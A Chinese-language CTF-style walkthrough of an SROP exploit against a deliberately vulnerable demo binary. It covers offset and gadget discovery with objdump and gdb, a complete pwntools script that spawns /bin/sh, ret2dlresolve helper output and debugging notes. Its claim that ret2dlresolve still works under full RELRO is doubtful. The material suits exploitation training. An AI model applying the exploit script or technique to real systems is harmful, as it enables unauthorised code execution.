# 演练：无 libc / 只有 `syscall` gadget —— SROP 一次成型（`pwn-srop-dlresolve-advanced`）

> 这篇演练的每个数字都来自实测：gadget 地址来自 `objdump`，偏移来自函数序幕反汇编，`rax=0xf` 与 `rsp` 指向 frame 来自 gdb 断点回显，frame 字节来自本 skill 的 `helper.py srop`，并与 pwntools `SigreturnFrame` 逐字节比对通过。题面按"无 libc、只有 syscall gadget"构造，源码 10 行，任何人可以重编重跑。

## 1. 题面与产物

题目 `srop_me`：非 PIE、NX、无 canary、无任何输出函数、只有 `read`/`write`，栈上 0x40 字节缓冲区被 `read(0, buf, 0x200)` 溢出；二进制里**没有 libc 可用地址，也没有 `pop rdi` 之外的复杂 gadget**，唯一的系统性 gadget 是 `syscall; ret`。等价最小复现（本地实跑用的就是它）：

```c
// srop_demo.c —— 与题面同构：只提供 SROP 需要的 gadget
#include <stdio.h>
#include <unistd.h>
char frame_area[0x400];          // 可写段：frame 落点（0x404060）
char binsh[] = "/bin/sh";        // execve 参数（0x404028）
__attribute__((naked)) void g_pop_rax(void) { __asm__ volatile("pop %rax; ret"); }
__attribute__((naked)) void g_pop_rdi(void) { __asm__ volatile("pop %rdi; ret"); }
__attribute__((naked)) void g_pop_rsi(void) { __asm__ volatile("pop %rsi; ret"); }
__attribute__((naked)) void g_pop_rdx(void) { __asm__ volatile("pop %rdx; ret"); }
__attribute__((naked)) void g_syscall(void) { __asm__ volatile("syscall; ret"); }
void vuln(void) { char buf[0x40]; write(1, "go\n", 3); read(0, buf, 0x200); }
int main(void) { setvbuf(stdout, NULL, _IONBF, 0); vuln(); return 0; }
```

```text
$ gcc -g -O0 -no-pie -fno-stack-protector -w -o srop_demo srop_demo.c
$ checksec --file=./srop_demo
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    Stripped: No
```

交接包（`artifacts/handoff.json`）里与本 skill 相关的片段——注意 `relro: "partial"` 与 `got_writable: true` 都**不重要**，SROP 一个字节的 GOT 都不用碰：

```json
{"file": "./srop_demo", "arch": "x86-64", "bits": 64, "type": "EXEC", "pie": false,
 "entry": "0x4011a0", "imagebase": "0x400000",
 "protections": {"nx": true, "pie": false, "canary": false, "relro": "partial",
                 "got_writable": true, "got_addr": "0x403ff0"},
 "imports": {"dynsym_count": 6, "plt_index": 1, "plt": "0x401040",
             "dangers": [{"symbol": "read", "category": "stack", "und": true,
                          "plt_index": 2, "plt": "0x401040", "got": "0x403ff8",
                          "note": "0x200 进 0x40 缓冲，三行就溢出"}]},
 "next_actions": ["算 ret 偏移", "确认 syscall gadget 与可写落点"]}
```

## 2. 静态定位

### 2.1 偏移：只认序幕反汇编

```text
$ objdump -d /tmp/srop_demo --no-show-raw-insn | sed -n '/<vuln>:/,/<main>:/p'
0000000000401160 <vuln>:
  401160:	push   %rbp
  401161:	mov    %rsp,%rbp
  401164:	sub    $0x40,%rsp        ← buf 起点 = rbp-0x40
  401181:	lea    -0x40(%rbp),%rax
  401185:	mov    $0x200,%edx
  40118a:	mov    %rax,%rsi         ← read 的目的地就是 buf
  401192:	call   401040 <read@plt>
```

`-O0` 无 canary 时函数序幕就是 `push rbp; mov rsp,rbp; sub $0x40,rsp`，所以：

```text
ret_off = 0x40(buf→rbp) + 8(saved rbp) = 0x48
```

**源码看着像 `char buf[0x40]` 就写 0x40，实测是 0x48**——这是本 skill 见到最多的一类错。同一类源码在夹具 `vuln`（多一个 `push rbx`，`sub rsp,0x58`）上实测是 **88 (0x58)**，pwndbg 原文：

```text
pwndbg> b *0x401533
pwndbg> run < /tmp/pin
Breakpoint 1, 0x0000000000401533 in main ()
pwndbg> p/x *(unsigned long*)($rbp+8)
$2 = 0x6161617861616177
pwndbg> cyclic -l *(long*)($rbp+8)
Finding cyclic pattern of 4 bytes: b'waaa' (hex: 0x77616161)
Found at offset 88
```

### 2.2 gadget 表：只认字节

```text
$ objdump -d /tmp/srop_demo --no-show-raw-insn | sed -n '/<g_pop_rax>/,/<main>/p'
0000000000401146 <g_pop_rax>:   401146: pop %rax   401147: ret
000000000040114b <g_pop_rdi>:   40114b: pop %rdi   40114c: ret
0000000000401150 <g_pop_rsi>:   401150: pop %rsi
000000000040115a <g_syscall>:   40115a: syscall    40115c: ret
```

```text
$ nm /tmp/srop_demo | grep -E ' g_(pop|syscall)| frame_area| binsh'
0000000000404028 D binsh
0000000000404060 B frame_area
000000000040115a T g_syscall
```

| 用途 | 地址 | 来源 |
| --- | --- | --- |
| `pop rax; ret` | `0x401146` | `nm` + `objdump` |
| `pop rdi; ret` | `0x40114b` | 同上 |
| `pop rsi; ret` | `0x401150` | 同上 |
| `pop rdx; ret` | `0x401155` | 同上 |
| `syscall; ret` | `0x40115a` | `objdump` 字节 `0f 05 c3` |
| frame 落点 | `0x404060` | `.bss`（`frame_area`） |
| `/bin/sh\0` | `0x404028` | `.data`（`binsh`） |

对照组：夹具 `vuln` 上同一套命令只给出 `leave ; ret` 一个有用 gadget，`objdump | grep -c syscall` = **0**，`ROPgadget` 全表 51 条没有 `pop rdi`——所以那道题**不能 SROP**，只能走 ret2dlresolve（§3.3 给真实数字）。

### 2.3 可写落点：按页判，不按节判

```text
$ info proc mappings        # gdb（pwndbg: vmmap 等价）
0x400000 0x401000 0x1000 0x0    r--p  /tmp/srop_demo
0x401000 0x402000 0x1000 0x1000 r-xp  /tmp/srop_demo
0x402000 0x403000 0x1000 0x2000 r--p  /tmp/srop_demo
0x403000 0x404000 0x1000 0x2000 r--p  /tmp/srop_demo
0x404000 0x405000 0x1000 0x3000 rw-p  /tmp/srop_demo    ← 整页可写
```

`0x404000-0x405000` 整页 `rw-p`：`.bss` 只到 `0x404460` 也不影响，frame 放 `0x404060 + 0x300` 依然合法——**判可写要看页，不看节大小**。

## 3. 动态实测

### 3.1 断在 syscall gadget 上，看"rax 是不是 15"

```text
$ gdb -q -batch -ex 'b *0x40115a' -ex 'run < /tmp/pin3' -ex 'p/x $rax' ... /tmp/srop_demo
Breakpoint 1, g_syscall () at /tmp/srop_demo.c:9
$1 = 0x0            ← rax：这次 syscall 是 read(rax=0)
$2 = 0x0            ← rdi = 0（fd）
$3 = 0x404060       ← rsi = frame_area
$4 = 0xf            ← rdx = 15：只读 15 字节
$5 = 0x7fffffffdfe0 ← rsp 指向「下一个 gadget」
0x7fffffffdfe0:	0x000000000040115a	0x0000000000000000
                    ↑ 第二个 syscall gadget：read 返回后 ret 直接跳它
$6 = 0xf            ← 单步进入 read 返回后：rax 已变成 0xf
```

结论：**`read` 的返回值就是 `rax`，只要喂 15 字节，第二次 `syscall` 就是 `rt_sigreturn`（nr=15）。** 这一步不需要 `pop rax`，但有了它更容易控制时序（本演练两套都用）。

### 3.2 frame 必须整段落在 `rsp` 上

第一次尝试（错误做法）：把 frame 写进 `frame_area`，然后在栈上 `syscall`：

```text
$ python3 exp_bad.py
[frame] len=248 (0xf8)
[recv] b''
[poll] -11          ← SIGSEGV，且没有任何输出
```

原因：`rt_sigreturn` 只读 **当前 `rsp` 指向的位置**；`frame_area` 里那 0xF8 字节写得再对，内核也不会去看。修正：把 frame 直接拼在链尾（同一段 payload），让 `rsp` 在 `syscall` 时正好指到它——`x/4gx $rsp` 里第一项就是 `0x40115a`，后面紧跟 frame 的 `uc_flags`。

### 3.3 同题不同路：夹具 `vuln` 上 ret2dlresolve 的真实数字

`vuln` 没有 `syscall`，但 `.plt`/`.dynsym`/`.bss` 齐全（`full RELRO`，`-z now`），所以正好用得上"RELRO 全开仍可 dlresolve"这条：

```text
$ python3 scripts/helper.py dlresolve --elf ./vuln --func system --addr 0x404100 --arch amd64
ret2dlresolve [amd64] func=system write_addr=0x404100
anchor  : dynsym=0x4003b8 dynstr=0x4004d8 jmprel=0x400610 plt0=0x401020 got.plt=0x403f98
layout  : pad_sym=8 pad_rel=17 blob=0x50 bytes
  sym   @ 0x404108 (+0x8 in blob)  st_name=15432 st_info=0x12
  str   @ 0x404120 (+0x20) = 'system'
  rela  @ 0x404138 (+0x38)  r_offset=0x404150 r_info=0x28e00000007
index   : sym_index=654 (0x28e)   reloc_index=631 (0x277)
```

`st_name=15432` 而 `DT_STRSZ=145`——**这不是 bug，是这条路的前提**：loader 用 `strtab + st_name` 去查名字，不校验上界，所以把 `"system\0"` 塞进 `.bss` 也能查得到。

## 4. 完整 exp

```python
#!/usr/bin/env python3
# srop_me / srop_demo 通杀：无 libc、无 leak，一次 rt_sigreturn 拿 shell
from pwn import *
context.log_level = "info"
context.arch = "amd64"

LOCAL, REMOTE, GDB = True, False, False
HOST, PORT = "127.0.0.1", 9999
BIN = "/tmp/srop_demo"

POP_RAX, POP_RDI, POP_RSI, POP_RDX = 0x401146, 0x40114b, 0x401150, 0x401155
SYSCALL  = 0x40115a                 # 0f 05 c3
FRAME_AREA, BINSH = 0x404060, 0x404028
PAD = 0x48                          # 0x40(buf→rbp) + 8(saved rbp)，序幕反汇编得出

# helper.py srop --arch amd64 --rax 59 --rdi 0x404028 --rip 0x40115a --rsp 0x404360
# 的原文（0xF8 字节），与 pwntools SigreturnFrame 逐字节一致（selftest 有断言）
FRAME = bytes.fromhex(
    "0000000000000000000000000000000000000000000000000000000000000000"
    "0000000000000000000000000000000000000000000000000000000000000000"
    "0000000000000000000000000000000000000000000000000000000000000000"
    "0000000000000000284040000000000000000000000000000000000000000000"
    "000000000000000000000000000000003b000000000000000000000000000000"
    "60434000000000005a1140000000000002020000000000003300000000002b00"
    "0000000000000000000000000000000000000000000000000000000000000000"
    "000000000000000000000000000000000000000000000000"
)
# 槽位自检：rdi@0x68=0x404028  rax@0x90=59  rsp@0xa0=0x404360  rip@0xa8=0x40115a
assert u64(FRAME[0x68:0x70]) == BINSH
assert u64(FRAME[0x90:0x98]) == 59
assert u64(FRAME[0xA0:0xA8]) == FRAME_AREA + 0x300
assert u64(FRAME[0xA8:0xB0]) == SYSCALL
assert u64(FRAME[0xB8:0xC0]) == (0x33 | (0x2B << 48))

def start():
    if GDB:
        return gdb.debug([BIN], gdbscript="b *0x40115a\nc")
    if LOCAL:
        return process(BIN)
    return remote(HOST, PORT)

p = start()
p.recvuntil(b"go\n")                                    # vuln 里的 write(1,"go\n",3)

assert len(FRAME) == 0xF8, len(FRAME)

# 链：rax=0 走 read 系统调用，把 15 字节读进 frame_area；read 返 15 → rax=15
#     → 下一个 syscall 即 rt_sigreturn，此时 rsp 正好指向紧跟其后的 frame
chain = flat(POP_RAX, 0, POP_RDI, 0, POP_RSI, FRAME_AREA, POP_RDX, 15,
             SYSCALL, SYSCALL)
p.send(b"A" * PAD + chain + FRAME)
sleep(0.2)                    # 关键：让第一次 read(0x200) 先返回，别把下一批也吞了
p.send(b"B" * 15)             # 只喂 15 字节 → rax=0xf
sleep(0.2)
p.sendline(b"echo PWNED_BY_SROP; id; exit")
sleep(0.5)
print(p.recvrepeat(2).decode("utf-8", "replace"))
p.close()
```

实跑回显：

```text
[+] Starting local process '/tmp/srop_demo': pid 3601
go
PWNED_BY_SROP
uid=0(root) gid=0(root) groups=0(root)
```

同一份 frame 也验证过与 helper 输出完全一致：

```text
[cmp] helper=248 bytes  pwntools=248 bytes  完全一致=True
[回显] HELPER_FRAME_SHELL_OK / uid=0(root) gid=0(root) groups=0(root)
[poll] 0
```

## 5. 画布记录

```python
canvas_upsert_node(node_id="ev_pad_0x48", title="证据：srop_demo ret_off=0x48",
    kind="evidence", summary="序幕 push rbp; mov rsp,rbp; sub $0x40,rsp → buf=rbp-0x40，ret=rbp+8，故 0x48",
    parent_ids=["sink_read_401192"], edge_label="verifies", address="0x401164",
    extracted_data=[{"label": "pad", "value": "0x48"},
                    {"label": "source", "value": "objdump <vuln> 序幕"},
                    {"label": "对照", "value": "夹具 vuln 实测 0x58（pwndbg cyclic -l 88）"}],
    canvas_meta={"offset_formula": "ret_off = 0x40 + 8 = 0x48",
                 "gdb": "Breakpoint 1, 0x0000000000401533 in main (); cyclic: Found at offset 88（夹具）",
                 "blocker": "无 libc、无 syscall 之外的 gadget"})

canvas_upsert_node(node_id="cap_srop_regs", title="能力：rt_sigreturn 全寄存器 @rax=15",
    kind="capability", summary="read 返 15 → rax=15 → syscall 进 rt_sigreturn；frame 0xF8 落 rsp",
    parent_ids=["ev_pad_0x48"], edge_label="escalates", address="0x40115a",
    extracted_data=[{"label": "syscall", "value": "0x40115a", "note": "0f 05 c3"},
                    {"label": "frame_size", "value": "0xf8"},
                    {"label": "frame_addr", "value": "0x404360"},
                    {"label": "gdb_rax_at_syscall", "value": "0xf", "note": "单步后 $6 = 0xf"}],
    canvas_meta={"offset_formula": "rax@0x90 rdi@0x68 rsp@0xa0 rip@0xa8 csgsfs@0xb8",
                 "gdb": "$4 = 0xf (rdx)  $5 = 0x7fffffffdfe0 → [rsp] = 0x40115a",
                 "blocker": "frame 必须整段在 rsp 上"})

canvas_upsert_node(node_id="act_srop_execve", title="动作：execve('/bin/sh')",
    kind="action", summary="frame: rax=59 rdi=0x404028 rip=0x40115a rsp=0x404360；实跑回显 PWNED_BY_SROP",
    parent_ids=["cap_srop_regs"], edge_label="pivots", address="0x40115a",
    extracted_data=[{"label": "binsh", "value": "0x404028"}, {"label": "rsp", "value": "0x404360"},
                    {"label": "poll", "value": "0", "note": "三次运行一致"}])

canvas_group_nodes(group_id="grp_chain_srop", title="利用链：srop_demo",
    summary="pad 0x48 → read 返 15 → rt_sigreturn → execve('/bin/sh')；frame 由 helper 生成并与 pwntools 对齐",
    member_ids=["ev_pad_0x48", "cap_srop_regs", "act_srop_execve"],
    parent_ids=["bin_srop_demo_400000"], collapsed_default=True)
```

## 6. 失败路径（都是真踩过的）

### 6.1 frame 写进 `.bss`，栈上没有帧 → SIGSEGV，无任何输出

```text
[frame] len=248 (0xf8)
[recv] b''
[poll] -11
```

定位：在 `syscall` gadget 上断，`x/4gx $rsp` 看到的是 `0x7fffffffdff0: 0x0 0x0`——`rsp` 指向栈上未初始化的 0，说明"帧不在 `rsp` 上"。
处置：frame 拼进同一段 payload、紧跟第二个 `syscall` gadget。

### 6.2 一次性 `send` 全发 → `rax=0xf8`，`syscall` 变成 `write`

```text
pwndbg> p/x $rax
$1 = 0xf8        ← 想让它返 15，结果第一次 read 把 frame 全读走了
```

定位：`read(0, buf, 0x200)` 会把管道里已有的字节一次取完，frame 被算进"读到的字节数"。
处置：`send(第一段)` → `sleep(0.2)` → `send(b"B"*15)`，两段之间必须让第一次 `read` 先返回。三次运行 `$rax` 都是 `0xf` 才算稳。

## 7. 验收

1. `python3 exp.py` 连续三次都打印 `PWNED_BY_SROP` + `uid=0(...)`，`p.poll()` 为 0。
2. gdb `b *0x40115a` 两次命中：第一次 `rax=0x0`（read）、第二次 `rax=0xf`（rt_sigreturn），`[rsp]` 两次都落在真实栈地址上且第二层紧跟 frame。
3. `python3 scripts/helper.py srop --arch amd64 --rax 59 --rdi 0x404028 --rip 0x40115a --rsp 0x404360` 的输出与 `bytes(SigreturnFrame())` 逐字节相等，`selftest --json` 的 `failed=0`。
